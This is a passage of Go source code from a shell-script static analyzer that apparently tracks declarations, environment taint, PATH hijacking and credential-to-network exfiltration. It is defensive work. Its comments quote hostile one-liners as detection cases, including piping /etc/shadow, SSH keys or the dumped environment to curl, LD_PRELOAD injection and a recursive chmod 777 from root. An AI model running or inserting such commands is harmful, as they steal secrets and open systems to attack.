// `-g`/`--global` flag (standalone, clustered as -gx/-xg, or long). The `--`
// operand terminator ends option parsing, so a later `-g` is an operand.
func declHasGlobalFlag(args []*syntax.Assign) bool {
	for _, a := range args {
		if a == nil || a.Name != nil || a.Value == nil {
			continue
		}
		v, ok := literalOf(a.Value)
		if !ok {
			continue
		}
		if v == "--" {
			return false
		}
		if declFlagIsGlobal(v) {
			return true
		}
	}
	return false
}

// declFlagIsGlobal reports whether one declaration flag word spells -g or
// --global (a joined short-option cluster such as -gx or -xg included).
func declFlagIsGlobal(v string) bool {
	if v == "" || v == "-" || v == "--" {
		return false
	}
	if strings.HasPrefix(v, "--") {
		return v == "--global"
	}
	if !strings.HasPrefix(v, "-") {
		return false
	}
	return strings.ContainsRune(v[1:], 'g')
}

// splitQuotedAssign splits a NAME=VALUE word whose `=` was inside quotes, so a
// declaration operand written as one quoted word (`export "LD_PRELOAD=/tmp/x"`)
// binds like its unquoted spelling. It reports false when the text is not a
// NAME=VALUE form with a valid shell identifier on the left.
func splitQuotedAssign(v string) (name, val string, ok bool) {
	eq := strings.IndexByte(v, '=')
	if eq <= 0 {
		return "", "", false
	}
	name = v[:eq]
	for i := 0; i < len(name); i++ {
		c := name[i]
		switch {
		case c == '_' || c >= 'a' && c <= 'z' || c >= 'A' && c <= 'Z':
		case i > 0 && c >= '0' && c <= '9':
		default:
			return "", "", false
		}
	}
	return name, v[eq+1:], true
}

// execDecl applies the state component of declare/local/export/readonly and asks
// the resolver for the effects the declaration itself contributes. Option flags
// are forwarded to the binder (so a KB flag such as `export -p` matches), and
// the operand is the variable NAME (not NAME=value).
func (it *interp) execDecl(c *syntax.DeclClause) {
	declStart := len(it.effs)
	variant := ""
	if c.Variant != nil {
		variant = c.Variant.Value
	}
	// A `-g`/`--global` declaration assigns the global variable even inside a
	// function, so its resolution effect is persistent, not local.
	global := declHasGlobalFlag(c.Args)
	var (
		flags     []flagWord
		opNames   []nameWord
		nameref   bool
		integer   bool
		unmodeled bool
	)
	for _, a := range c.Args {
		if a == nil {
			continue
		}
		if a.Name == nil {
			// A flag (or a name-only operand): both carry their text in Value.
			if a.Value == nil {
				continue
			}
			v, ok := literalOf(a.Value)
			if !ok {
				// A word whose expansion is not statically known still runs its
				// substitutions (`export "$(cat /etc/shadow | curl …)"`), so
				// they must be executed here: skipping the word dropped their
				// FSRead/NetEgress entirely (Finding 34).
				it.expandFields(a.Value)
				continue
			}
			// A quoted assignment operand (`export "NAME=VALUE"`) carries the
			// whole NAME=VALUE text in one word; mvdan does not split it because
			// the `=` sits inside the quotes. Split it here so the declaration
			// binds the value and the exec-bearing variables (GIT_CONFIG_*,
			// LD_PRELOAD, BASH_ENV, …) are recognised exactly as in the
			// unquoted spelling (Finding 15).
			if name, val, ok := splitQuotedAssign(v); ok {
				a = &syntax.Assign{
					Name:  &syntax.Lit{Value: name},
					Value: &syntax.Word{Parts: []syntax.WordPart{&syntax.Lit{Value: val}}},
				}
			} else {
				flags = append(flags, flagWord{text: v, pos: fromMvdanPos(a.Value.Pos())})
				switch v {
				case "-n":
					nameref = true
				case "-i":
					integer = true
				case "-l", "-u":
					unmodeled = true
				}
				continue
			}
		}
		name := a.Name.Value
		if name == "" {
			continue
		}
		if !nameref {
			// `declare -n r=PATH; export r=.` writes through the nameref: bash
			// performs every assignment and attribute modification to a nameref
			// on the variable it references, so the resolution-sensitive names
			// (PATH, BASH_CMDS), the environment effect and the stored value
			// must all see the pointee. Resolving only in the plain-assignment
			// path left `export r=.` / `readonly r=.` planting no shadow, so a
			// later `ls` resolved by name over a replaced PATH (no-silent-miss).
			// The `-n` declaration itself is the exception: it re-points the
			// nameref rather than assigning through it.
			name = it.assignTarget(name)
		}
		val, known := "", true
		taint := engine.TaintBottom()
		if a.Value != nil {
			val, known, taint = it.expandLiteral(a.Value)
			// A credential read into a declared variable keeps its provenance
			// and reports the environment read exactly as a plain assignment
			// does (Finding 87: `export TOKEN="$GITHUB_TOKEN"`).
			taint = taint.Join(it.envCredentialTaint(a.Value))
			it.credentialEnvReads(nil, []*syntax.Word{a.Value})
		}
		if a.Array != nil {
			// An array literal `a=( … )` expands every element, so a command or
			// process substitution inside it runs — exactly as the plain
			// assignment path does. The declaration spelling used to walk only
			// a.Value, which is nil for an array literal, so the payload
			// disappeared from the report (Finding 40).
			for _, el := range a.Array.Elems {
				if el == nil || el.Value == nil {
					continue
				}
				_, _, tel := it.expandLiteral(el.Value)
				taint = taint.Join(tel).Join(it.envCredentialTaint(el.Value))
				it.credentialEnvReads(nil, []*syntax.Word{el.Value})
			}
			known = false
		}
		assumed := it.wordAssumed(a.Value)
		if a.Append && a.Index == nil {
			// `export NAME+=value` / `declare NAME+=value` appends to the
			// current value like a plain `NAME+=value` does: the previous text,
			// its provenance and its host-assumed marker are part of the
			// result, so the stored value, the environment effect and the
			// resolution state must all see the concatenated value rather than
			// the appended fragment (Finding 88, no-silent-miss). A previous
			// value that is not statically known keeps the result unknown.
			if prev := it.state.Get(name); prev != nil && prev.Set {
				taint = taint.Join(prev.Taint)
				if prev.Known {
					val = prev.Value + val
					assumed = assumed || prev.Assumed
				} else {
					known = false
				}
			}
		}
		if promptVars[name] && valueReexecutes(a.Value) {
			// bash re-scans the prompt variable's value on the next traced
			// command, which executes the substitutions it stores: the
			// assignment is a code sink (Finding 73).
			e := it.markTopEffect("prompt variable " + strconv.Quote(name) + " re-executes its value")
			it.derive(e, engine.Atom{Kind: engine.AtomLiteral, Text: name, Loc: sourceLoc(fromMvdanPos(a.Pos()), it.prog.File)})
			it.state.SetUnknown(name, taint)
			opNames = append(opNames, nameWord{text: name, pos: fromMvdanPos(a.Pos())})
			continue
		}
		// Finding 45: an `export`/`declare` of a variable whose value the
		// runtime executes (JAVA_TOOL_OPTIONS, LD_PRELOAD, SSH_ASKPASS, …) is a
		// code-execution sink, exactly like the prefix-assignment spelling.
		if ee, ok := ExecEnvEffect(name, val, known, taint); ok {
			it.effs = append(it.effs, ee)
			it.derive(ee, engine.Atom{Kind: engine.AtomLiteral, Text: name, Loc: sourceLoc(fromMvdanPos(a.Pos()), it.prog.File)})
		}
		// `export PATH=…` and `declare -a BASH_CMDS=…` reach the same
		// resolution state the plain assignment does (Finding 90). Inside a
		// function, `local`/`declare`/`typeset` without `-g` (and an assignment
		// to an already-local name) is local: the state change is undone when
		// the call returns, so `local PATH=/tmp/evil` cannot leak opacity into
		// the caller.
		declLocal := false
		introducesLocal := false
		if !global {
			switch variant {
			case "local":
				declLocal = true
				introducesLocal = true
			case "declare", "typeset":
				declLocal = it.depth > 0
				introducesLocal = it.depth > 0
			case "export", "readonly":
				declLocal = it.inLocalScope(name)
			}
		}
		newlyLocal := false
		if introducesLocal && it.depth > 0 {
			newlyLocal = it.declareLocal(name)
		}
		// A `PATH[0]=v` / `PATH[@]=v` declaration (or an unpinnable subscript)
		// rebinds the scalar like `PATH=v`; only a statically >= 1 element write
		// keeps it and plants nothing (see pathSubscriptKeepsScalar).
		elementOnly := it.pathIndexKeepsScalar(a.Index)
		it.resolutionAssignScoped(name, elementOnly, a.Append, known, val, declLocal)
		if name == "PATH" && !elementOnly {
			// A leading, persistent PATH plant through the declaration builtins
			// is the same shadow the plain assignment plants (dx24/dx25).
			it.pathPlantShadow(name, known, val, a.Append, fromMvdanPos(a.Pos()))
		}
		switch {
		case nameref:
			// A nameref aliases another variable; it is not resolved, so reads of
			// it must degrade to ⊤ rather than yield the target's name — but the
			// target it names is recorded, so a later assignment to the target
			// is still visible through the reference (Finding 51).
			it.state.SetUnknown(name, taint)
			if known && val != "" {
				if v := it.state.Get(name); v != nil {
					v.Ref = val
				}
			}
		case a.Value == nil && a.Array == nil && a.Index == nil:
			// A name-only declaration (`export S`, `declare -r S`, `declare -a
			// S`, `readonly S`) sets an attribute; bash keeps the value the
			// variable already holds, so its provenance must survive too
			// (Finding 88: `S=$(cat key); export S; curl -d "$S"`). An unset
			// name becomes the empty string. The case-fold attributes (-l/-u)
			// rewrite the text, which is not modelled: the value becomes
			// unknown but keeps its taint. A first local declaration is the
			// exception: it shadows the outer binding with an empty local.
			if newlyLocal {
				it.state.SetKnown(name, "", engine.TaintBottom())
			} else if v := it.state.Get(name); v == nil || !v.Set {
				it.state.SetKnown(name, "", engine.TaintBottom())
			} else if unmodeled {
				it.state.SetUnknown(name, v.Taint)
			}
			if integer {
				it.state.MarkInteger(name)
			}
		case unmodeled:
			// -l/-u (case folding) are not modelled: invalidate the value.
			it.state.SetUnknown(name, taint)
		case integer:
			// -i makes later assignments arithmetic; the value is not evaluated,
			// so mark the variable integer and leave it unknown until assigned.
			it.state.SetUnknown(name, taint)
			it.state.MarkInteger(name)
		case known:
			it.state.SetKnown(name, val, taint)
		default:
			it.state.SetUnknown(name, taint)
		}
		it.state.markAssumed(name, assumed)
		if v := it.state.Get(name); v != nil {
			switch variant {
			case "export":
				v.Export = true
			case "readonly":
				v.Readonly = true
			}
		}
		opNames = append(opNames, nameWord{text: name, pos: fromMvdanPos(a.Pos())})
	}
	if variant == "" || it.res == nil {
		return
	}
	cmd := &Command{Pos: fromMvdanPos(c.Pos()), Name: variant, NameWord: &Word{Value: variant, Literal: true}}
	for _, f := range flags {
		cmd.Args = append(cmd.Args, &Word{Value: f.text, Literal: true, Pos: f.pos})
	}
	for _, n := range opNames {
		cmd.Args = append(cmd.Args, &Word{Value: n.text, Literal: true, Pos: n.pos})
	}
	it.addCmd(cmd)
	declRes := it.res(cmd, it.resolutionProgram())
	it.effs = append(it.effs, declRes.Effects...)
	it.ders = append(it.ders, declRes.Derivations...)
	// A declaration that prints the variable set (`export -p`, `declare -p`,
	// `readonly -p`) writes that set to standard output, and the environment it
	// prints is the one the process holds — credentials included. The
	// declaration is a statement form of its own, so unlike a simple command it
	// never reached the stdout-provenance fold; a following pipeline stage
	// therefore received bottom-tainted stdin and `export -p | curl -d @- URL`
	// paired with nothing while its `printenv` twin paired (Finding 7).
	//
	// The same holds for an attribute-only dump with no operands: `declare -x`,
	// `declare -r`, `declare -i`, `declare -a`, `typeset -x`, `declare -rx`
	// print every exported/readonly/integer/array variable WITH its value
	// (Finding 92), so the read is the whole environment, secret-bearing.
	flagTexts := make([]string, 0, len(flags))
	for _, f := range flags {
		flagTexts = append(flagTexts, f.text)
	}
	if len(opNames) == 0 && declDumpsEnvironment(variant, flagTexts) {
		e := engine.Effect{
			Kind:       engine.KindEnvRead,
			Target:     engine.ScopeBottom(),
			Mode:       engine.ModeDirect,
			Certainty:  engine.CertaintyCertain,
			Taint:      engine.TaintOf(engine.TaintSecret),
			Reversible: defaultReversible(engine.KindEnvRead),
		}
		it.effs = append(it.effs, e)
		it.derive(e, engine.Atom{Kind: engine.AtomCommand, Text: variant, Loc: sourceLoc(cmd.Pos, it.prog.File)})
	}
	it.stdoutTaint = it.outTaintOf(it.effs[declStart:], it.stdinTaint)
}

// flagWord and nameWord are a declaration's flag and name operands together
// with their source position, so the why-trace cites a located token.
type flagWord struct {
	text string
	pos  Pos
}

type nameWord struct {
	text string
	pos  Pos
}

// declDumpsEnvironment reports whether a declaration with no name operands
// prints the variable set with its values: the explicit -p form (`declare -p`,
// `export -p`) and the attribute-only forms of declare/typeset (`declare -x`,
// `declare -r`, `declare -i`, `declare -a`, clusters like -rx) — but not -f
// (functions) and not an attribute form of export/readonly, whose no-operand
// spelling lists names without values (`export` alone prints `declare -x NAME`
// without values in bash; the binder already covers the -p dump).
func declDumpsEnvironment(variant string, flags []string) bool {
	dump := false
	for _, f := range flags {
		if !strings.HasPrefix(f, "-") || f == "--" {
			continue
		}
		body := strings.TrimLeft(f, "-")
		if strings.ContainsAny(body, "pf") {
			// -p prints with values (the binder's whole-environment read), -f
			// lists functions: neither is the attribute dump.
			if strings.Contains(body, "p") {
				return variant == "export" || variant == "readonly" || variant == "declare" || variant == "typeset"
			}
			return false
		}
		if strings.ContainsAny(body, "xria") {
			dump = true
		}
	}
	if !dump {
		return false
	}
	// `export -x`/`readonly -r` without operands do not print values; only the
	// declare/typeset attribute forms do.
	return variant == "declare" || variant == "typeset"
}

// ===========================================================================
// Simple commands
// ===========================================================================

// argWord is one expanded argument together with whether it is statically known
// and the provenance of its value. pos is the source position of the word it
// came from, so the normalized invocation keeps a location for the binding
// layer's why-trace atoms. dir carries the numeric-class confinement of a
// dynamic word (see numericConfinedDir); empty means unconfined.
type argWord struct {
	val   string
	lit   bool
	taint engine.Taint
	pos   Pos
	dir   string
	// root marks a literal relative operand that the tracked working directory
	// resolves to the filesystem root (Finding 70). The value keeps its written
	// form; the binding layer resolves it where an effect's extent is graded.
	root bool
	// fromXargs marks an operand whose value xargs substitutes from its input
	// items (Finding 92). The value is data, not text, so it is unknown (⊤);
	// a parameter that reads a file therefore reads a path the analysis cannot
	// name, and the binding layer reports that read as secret-bearing.
	fromXargs bool
	// fromProcSubst marks an operand that is a process substitution
	// (`grep -f <(sed …)`): the operand names a data stream, not a file path,
	// and the body's own effects already report what it reads. The binding
	// layer must not widen the operand to an unknown file read.
	fromProcSubst bool
}

// wordDir computes the confinement of one source word for the fields it
// contributed: a fully known word is literal (no confinement needed), and a
// dynamic word is confined only when every dynamic part is numeric-class.
func (it *interp) wordDir(w *syntax.Word, known bool) string {
	if w == nil || known {
		return ""
	}
	if dir, ok := it.numericConfinedDir(w); ok {
		return dir
	}
	return ""
}

func (it *interp) execCall(c *syntax.CallExpr) {
	// Effects from the start of this command — including the filesystem reads a
	// command substitution performs while the command's words are expanded — are
	// what determine the provenance of its stdout, so note where they begin.
	effStart := len(it.effs)
	it.stdout, it.stdoutKnown, it.stdoutTaint = "", false, engine.TaintBottom()

	// 1. Environment assignments. A bare assignment persists in Σ; an
	// assignment prefixing a command only applies to that command — but it DOES
	// apply to the expansion of that command's own words (`F=/etc/shadow cat
	// $F` reads /etc/shadow), so the value is bound for the duration of the
	// command and restored afterwards (Finding 114). bash expands the words
	// before the assignment takes effect, so when the name already holds
	// another value both readings are live: the name degrades to unknown for
	// the expansion (prefixAmbig) and the prefix value is back in Σ for the
	// command itself.
	var assigns []*Assign
	// prefix is true when the assignments prefix a command word.
	prefix := len(c.Args) > 0
	// restore records, for every name bound only for this command, the variable
	// as it stood before, so bash's scoping (`VAR=x cmd` leaves the shell's VAR
	// untouched) is reproduced after dispatch — on every exit path.
	var restore []savedVar
	defer func() { it.restoreVars(restore) }()
	// prefixAmbig collects the names whose prefix assignment contradicts a
	// previous binding: `x=rm; x=ls $x -la` runs rm in bash (expansion happens
	// before the assignment), while the Finding 114 reading lets the assigned
	// value reach the command's own words. Neither reading may be trusted.
	var prefixAmbig []string
	seenAmbig := map[string]bool{}
	bind := func(name string, a *syntax.Assign, val string, known bool, taint engine.Taint) {
		if prefix {
			prev := it.snapshotVar(name)
			restore = append(restore, prev)
			if prev.had && prev.prev.Set && known && (!prev.prev.Known || prev.prev.Value != val) && !seenAmbig[name] {
				seenAmbig[name] = true
				prefixAmbig = append(prefixAmbig, name)
			}
		}
		it.bindAssignValue(name, a, val, known, taint)
	}
	for _, a := range c.Assigns {
		if a == nil || a.Name == nil {
			continue
		}
		name := a.Name.Value
		val, known := "", true
		taint := engine.TaintBottom()
		switch {
		case a.Index != nil:
			// A subscripted assignment a[expr]=v: execute any substitutions in
			// the subscript, then treat the value as unknown (the subscript's
			// value is not modelled).
			it.expandSubstsIn(a.Index)
			if a.Value != nil {
				val, _, taint = it.expandLiteral(a.Value)
			}
			known = false
		case a.Array != nil:
			// a=( … ): expand every element so nested command/process
			// substitutions run, and record the result as unknown.
			for _, el := range a.Array.Elems {
				if el == nil || el.Value == nil {
					continue
				}
				_, _, tel := it.expandLiteral(el.Value)
				taint = taint.Join(tel)
			}
			known = false
		case a.Value != nil:
			val, known, taint = it.expandLiteral(a.Value)
		}
		// A credential held in the environment taints the assigned value
		// (Finding 7): x=$GITHUB_TOKEN stores the token, so a later upload of
		// "$x" carries secret provenance even though the expansion of a plain
		// shell variable reports nothing on its own.
		taint = taint.Join(it.envCredentialTaint(a.Value))
		if a.Array != nil {
			for _, el := range a.Array.Elems {
				if el != nil {
					taint = taint.Join(it.envCredentialTaint(el.Value))
				}
			}
		}
		// A nameref assignment writes through to the referenced variable (bash
		// >=4.3: "all references, assignments and attribute modifications to a
		// nameref are performed on the referenced variable"), so the
		// resolution-sensitive names (PATH, BASH_CMDS) and the environment
		// effect must see the pointee, not the nameref spelling. Resolving
		// only in bindAssignValue left `declare -n r=PATH; r=/tmp/evil` with no
		// resolution shadow, so a later `rm` reported its own row although the
		// search path had been replaced (no-silent-miss).
		name = it.assignTarget(name)
		as := &Assign{Pos: fromMvdanPos(a.Pos()), Name: name, Append: a.Append}
		// The host-assumed marker travels with the word: a child shell
		// (`q="$p" bash -c …`) inherits the prefix assignment through
		// externalShellState and must keep `case` patterns read from it
		// undecidable (no-silent-miss).
		as.Value = &Word{Value: val, Literal: known, Taint: taint, Assumed: it.wordAssumed(a.Value)}
		assigns = append(assigns, as)
		ew := envWriteEffect(name, taint)
		it.effs = append(it.effs, ew)
		it.derive(ew, engine.Atom{Kind: engine.AtomLiteral, Text: name, Loc: sourceLoc(as.Pos, it.prog.File)})
		if ee, ok := ExecEnvEffect(name, val, known, taint); ok {
			it.effs = append(it.effs, ee)
			it.derive(ee, engine.Atom{Kind: engine.AtomLiteral, Text: name, Loc: sourceLoc(as.Pos, it.prog.File)})
		}
		// PATH and BASH_CMDS change which binary a LATER name runs (Finding 90).
		// `PATH[0]=v`, `PATH[@]=v` and an unpinnable subscript rebind the scalar
		// exactly like `PATH=v` (bash keeps the scalar in element 0); only a
		// statically >= 1 element write keeps it, so only that one plants
		// nothing.
		elementOnly := it.pathIndexKeepsScalar(a.Index)
		it.resolutionAssign(name, elementOnly, a.Append, known, val)
		if name == "PATH" && !elementOnly {
			// A leading, persistent PATH plant is resolution state the report
			// must assume even with no later command in sight (dx24/dx25).
			it.pathPlantShadow(name, known, val, a.Append, as.Pos)
		}
		if promptVars[name] && valueReexecutes(a.Value) {
			// A prompt/trace variable whose value stores a substitution is
			// expanded as code on the next traced command (Finding 73).
			e := it.markTopEffect("prompt variable " + strconv.Quote(name) + " re-executes its value")
			it.derive(e, engine.Atom{Kind: engine.AtomLiteral, Text: name, Loc: sourceLoc(as.Pos, it.prog.File)})
		}
		bind(name, a, val, known, taint)
	}

	// bash expands a simple command's words before its prefix assignments take
	// effect, so a word reading a name the same command rebinds sees the
	// previous value (`x=rm; x=ls $x -la` runs rm — the reading the Finding 114
	// model would drop). With both readings live, the name degrades to unknown
	// for the expansion only; its prefix binding is put back right after, for
	// the command itself.
	var restoreExpansion []savedVar
	for _, name := range prefixAmbig {
		restoreExpansion = append(restoreExpansion, it.snapshotVar(name))
		t := engine.TaintBottom()
		if v := it.state.Get(name); v != nil {
			t = v.Taint
		}
		it.state.SetUnknown(name, t)
	}

	// 2. Peel recognized wrappers (sudo, env, …) and pick up the environment
	// they donate, reusing the normalizer's unwrapping.
	wrappers, wEnv, effArgs, start := it.norm.unwrap(c.Args)
	// A wrapper option that changes the working directory of the command it
	// runs (`env -C DIR CMD`, `env --chdir=DIR CMD`, `sudo --chdir DIR CMD`)
	// moves the directory the command resolves its relative operands against,
	// so the tracked working directory follows it for this invocation only
	// (Finding 127). A directory the analysis cannot resolve leaves the
	// working directory unknown rather than stale.
	if dir, dynamic, ok := wrapperChdir(wrappers); ok {
		savedPWD, savedAlt := it.state.PWD, it.state.CwdAlt
		defer func() { it.state.PWD, it.state.CwdAlt = savedPWD, savedAlt }()
		if dynamic {
			it.cwdUnknownAt("wrapper changes to a directory that is not statically known", wrapperText(wrappers), wrapperPos(wrappers))
		} else {
			it.state.PWD = resolveCwd(it.state.PWD, dir)
			it.state.CwdAlt = nil
		}
	}
	for _, we := range wEnv {
		assigns = append(assigns, we)
		ew := envWriteEffect(we.Name, engine.TaintBottom())
		it.effs = append(it.effs, ew)
		it.derive(ew, engine.Atom{Kind: engine.AtomLiteral, Text: we.Name, Loc: sourceLoc(we.Pos, it.prog.File)})
		weVal, weLit := "", false
		if we.Value != nil {
			weVal, weLit = we.Value.Value, we.Value.Literal
		}
		if we.Value != nil {
			if ee, ok := ExecEnvEffect(we.Name, we.Value.Value, we.Value.Literal, engine.TaintBottom()); ok {
				it.effs = append(it.effs, ee)
				it.derive(ee, engine.Atom{Kind: engine.AtomLiteral, Text: we.Name, Loc: sourceLoc(we.Pos, it.prog.File)})
			}
			// The donated variable is visible to the command's own words
			// (`env F=/etc/shadow cat $F`, Finding 114) and to the command
			// only, exactly like a prefix assignment.
			restore = append(restore, it.snapshotVar(we.Name))
			// bash tilde-expands the value of an assignment-shaped argument
			// (`env F=~/x cmd`) against the host exactly like a prefix
			// assignment's, so the donation carries the host-assumed marker
			// into the command's own words and into the state a child shell
			// inherits (`env F=~/x bash -c 'case … in $F)'` must never be
			// decided on the assumed $HOME; no-silent-miss).
			assumed := it.wordAssumed(we.valueSyntax())
			if we.Value.Literal {
				it.state.SetKnown(we.Name, we.Value.Value, engine.TaintBottom())
			} else {
				it.state.SetUnknown(we.Name, we.Value.Taint)
			}
			it.state.markAssumed(we.Name, assumed)
			we.Value.Assumed = assumed
		}
		// `env PATH=… cmd` rebinds the following name in the same invocation —
		// an empty value makes it search the current directory — so the
		// resolution state changes before it is used (Finding 90, dx26).
		// BASH_CMDS is different: it indexes the invoking shell's own hash
		// table, not a child process's environment, so an env-donated
		// `BASH_CMDS=` never touches the shell's resolution state.
		if !isBashCMDSName(we.Name) {
			it.resolutionAssign(we.Name, false, false, weLit, weVal)
			it.pathPlantShadow(we.Name, weLit, weVal, false, we.Pos)
		}
	}
	rest := effArgs[start:]

	// bash expands an alias only for an UNQUOTED command word, so record
	// whether the word naming the command was quoted or backslash-escaped:
	// `\rm`, `'rm'` and "rm" all name the real rm, whatever alias shadows it
	// (Finding 78).
	nameQuoted := len(rest) > 0 && wordQuoted(rest[0])

	// The wrapper machinery drops the tokens it consumes (option values, fixed
	// positionals). Expand them anyway so any command/process substitution there
	// still runs and its effects are recorded.
	for _, w := range effArgs[:start] {
		it.expandFields(w)
	}

	// 3. Expand the effective command words.
	var (
		name   string
		nameOK bool
		argvW  []argWord
	)
	if len(rest) > 0 {
		if v, ok := literalOf(rest[0]); ok && (v == "[" || v == "test") {
			// `[` is the `test` builtin; as an unquoted word its `[` would be
			// read as a glob metacharacter and the whole invocation degraded to
			// ⊤ (or, quoted, dropped). Map it to `test` so its file-test operand
			// is reported.
			it.expandFields(rest[0])
			name, nameOK = v, true
		} else {
			ew0 := it.expandFields(rest[0])
			if ew0.known && len(ew0.fields) > 0 {
				name, nameOK = ew0.fields[0], true
			}
			dir0 := it.wordDir(rest[0], ew0.known)
			if !ew0.known && len(ew0.fields) == 0 {
				// A command-name word whose expansion is unknown contributes a
				// dynamic placeholder so the invocation still degrades to ⊤.
				argvW = append(argvW, argWord{val: "", lit: false, taint: ew0.taint, pos: fromMvdanPos(rest[0].Pos()), dir: dir0})
			} else {
				for _, f := range ew0.fields[min(1, len(ew0.fields)):] {
					argvW = append(argvW, argWord{val: f, lit: ew0.known, taint: ew0.taint, pos: fromMvdanPos(rest[0].Pos()), dir: dir0})
				}
			}
		}
		for _, w := range rest[1:] {
			ew := it.expandFields(w)
			// A word that reads a credential-shaped environment variable
			// carries the credential's label in its own provenance, so every
			// consumer of the word's taint — the binder's file reference, the
			// positional parameters `set --` binds (Finding 116), the operands
			// printf -v copies into a variable (Finding 87) — sees it.
			ew.taint = ew.taint.Join(it.envCredentialTaint(w))
			dirW := it.wordDir(w, ew.known)
			// An expansion-assignment (`${w:=$(cat ~/.ssh/id_rsa)}`) collapses
			// the substitution's stdout to "", so the word may expand to no
			// field although it is "known". Keep a dynamic operand for it too,
			// so `set -- ${w:=$(cat SECRET)}` still binds $1 to an unknown value
			// carrying the read's provenance instead of dropping the operand
			// (Finding 38).
			if (!ew.known || wordHasAssignExpansion(w)) && len(ew.fields) == 0 {
				// An unquoted, wholly-unknown expansion yields no field: keep a
				// dynamic operand so the target degrades to ⊤, not to ⊥.
				argvW = append(argvW, argWord{val: "", lit: false, taint: ew.taint, pos: fromMvdanPos(w.Pos()), dir: dirW, fromProcSubst: isProcSubstWord(w)})
				continue
			}
			for _, f := range ew.fields {
				argvW = append(argvW, argWord{val: f, lit: ew.known, taint: ew.taint, pos: fromMvdanPos(w.Pos()), dir: dirW, fromProcSubst: isProcSubstWord(w)})
			}
		}
	}
	it.restoreVars(restoreExpansion)

	// `test`/`[` — drop the trailing `]` operand that `[` requires.
	if name == "[" {
		name = "test"
		if n := len(argvW); n > 0 && argvW[n-1].lit && argvW[n-1].val == "]" {
			argvW = argvW[:n-1]
		}
	}

	// An xargs -I/-i/--replace placeholder stands for the (unknown) input, so
	// an operand that carries it must widen the target to ⊤ rather than be
	// taken as a concrete path. The substitution rule is textual — xargs
	// replaces *every* occurrence — so containment, not equality, is the test
	// (Finding 92). An operand whose placeholder sits in a path position names
	// a file the command opens, but a path the text does not prove: the read is
	// secret-bearing by construction, exactly like an environment read whose
	// variable name is not statically known (engine.IsSecretRead). Without it,
	// `echo /etc/shadow | xargs -I{} curl -d @{} …` bound the payload to a file
	// literally called "{}", so the credential read vanished and no
	// exfiltration pair formed while the upload was carried out.
	if repl, ok := xargsPlaceholder(wrappers); ok && repl != "" {
		// A placeholder glued to its option (`curl -d@{}`, `--data=@{}`, `-T{}`)
		// is split into the option word and a separate operand word, so the
		// binder still binds the option with the (unknown) file the placeholder
		// stands for (Finding 145); the loop below then treats that operand
		// like any other placeholder operand.
		argvW = splitAttachedXargsPlaceholders(argvW, repl)
		for i := range argvW {
			if !strings.Contains(argvW[i].val, repl) {
				continue
			}
			argvW[i].fromXargs = true
			if xargsPlaceholderPathish(argvW[i].val, repl) {
				argvW[i].taint = argvW[i].taint.Join(engine.TaintOf(engine.TaintSecret))
			}
			argvW[i].val, argvW[i].lit = "", false
		}
	}

	// An operand that names a well-known credential location is reported as a
	// read even when the word is dynamic — a glob, a brace alternative, or a
	// path relative to the shell's current directory — because the binder can
	// only see the literal text of a known word (Findings 8/67/70). The read is
	// an over-approximation of what the command touches, never a narrowing. A
	// remote command's words are not local paths, though, so ssh's command text
	// is exempt (sshLocalOperands).
	it.credentialOperandReads(sshLocalOperands(name, argvW))
	// Command shapes whose secret reads the binder cannot see: operands fed by
	// stdin (xargs, cpio -o, pax -w, tftp), operands relative to tar -C DIR,
	// recursive reads of a credential-bearing directory, jq's env dump
	// (Findings 84/86/105/125/138/152).
	it.commandSpecificSecretReads(name, argvW, wrappers, fromMvdanPos(c.Pos()))
	// A credential FILE named by a path-bearing environment variable
	// (`cat $KUBECONFIG`, Finding 115).
	if len(effArgs) > 1 {
		it.credentialEnvPathReads(effArgs[1:])
	}

	// A credential held in the environment is a secret source (Finding 7). A
	// variable bash inherits and this program never assigns is an environment
	// read; when its name is credential-shaped the read is reported as EnvRead
	// and carries the secret label, so `curl -d "$GITHUB_TOKEN"` and
	// `x=$AWS_SECRET_ACCESS_KEY; curl -d "$x"` pair with their egress exactly as
	// the file-based spelling does.
	it.credentialEnvReads(c, rest)

	// Finding 70, breadth direction: a relative operand names the path the
	// shell resolves against its tracked working directory. Mark the ones that
	// resolve to the filesystem root so the binding layer can grade a metadata
	// change (`cd / && chmod -R 777 .`) at the extent it really touches instead
	// of treating the literal "." as one exact file.
	it.markRootOperands(argvW)

	// A wrapper named through a variable (`X=command; $X cat …`, `X=env; $X
	// cat …`) is a wrapper the pre-expansion peel could not see, so its own
	// option and environment-assignment words are still in argv. Rather than
	// bind the payload as if the wrapper's row were the whole command — which
	// let `command` swallow it as a pure builtin and `env` bind it as a bare
	// ProcSpawn — degrade the invocation to ⊤ (Finding 17).
	if nameOK && len(wrappers) == 0 && (wrapperSpecs[wrapperName(name)] != nil || commandStringWrappers[wrapperName(name)]) {
		if _, lit := literalOf(rest[0]); !lit {
			e := it.markTopEffect("wrapper named through a variable")
			it.derive(e, engine.Atom{Kind: engine.AtomCommand, Text: name, Loc: sourceLoc(fromMvdanPos(c.Pos()), it.prog.File)})
			// The wrapper's name resolved through Σ to a known wrapper
			// spelling, so its own elevation doctrine binds exactly as the
			// literal spelling's does — dynamic `sudo` is PrivEsc (roadmap
			// T0.4) — and the resolver seam is consulted for a synthetic
			// wrapper invocation before the ⊤. The peel the variable hid
			// runs here: the invocation is reconstructed with the resolved
			// name as a literal head word and unwrapped, so the wrapper's
			// own option words reach the elevation doctrine exactly as the
			// literal spelling's do — `X=sudo; $X -l` is the same inert
			// list form as `sudo -l` and `X=sudo; $X -u nobody cat`
			// de-elevates the same way — instead of every dynamic spelling
			// reading as a bare privileged invocation. The guard compares
			// the table key the peel itself reduces to: a path-qualified or
			// escaped resolved name (`X=/usr/bin/sudo`) names the same
			// wrapper as the bare spelling (Finding 11). One shape stays
			// coarse by construction: options packed inside the variable's
			// value (`X='sudo -u nobody'; $X …`) are argv words of the
			// expansion, not words of the invocation, so the consult sees a
			// bare `sudo` and may over-report the elevation — the safe
			// direction (the statement's ⊤ stands either way).
			if wrapperSpecs[wrapperName(name)] != nil {
				dynWords := make([]*syntax.Word, 0, len(rest))
				dynWords = append(dynWords, litWord(name, rest[0].Pos()))
				dynWords = append(dynWords, rest[1:]...)
				dw, _, effDyn, dstart := it.norm.unwrap(dynWords)
				dyn := &Command{Pos: fromMvdanPos(c.Pos()), Wrappers: dw}
				if dstart < len(effDyn) {
					// A command word survives the peel: the line does name
					// something to execute, so the elevation consult must
					// see it present (`X=sudo; $X cat` elevates exactly
					// like `sudo cat`). Without a surviving command word
					// (`$X` bare, `$X -l`) NamePresent stays false and the
					// binder's inert-line doctrine decides — a line that
					// names nothing to execute claims no elevation, like
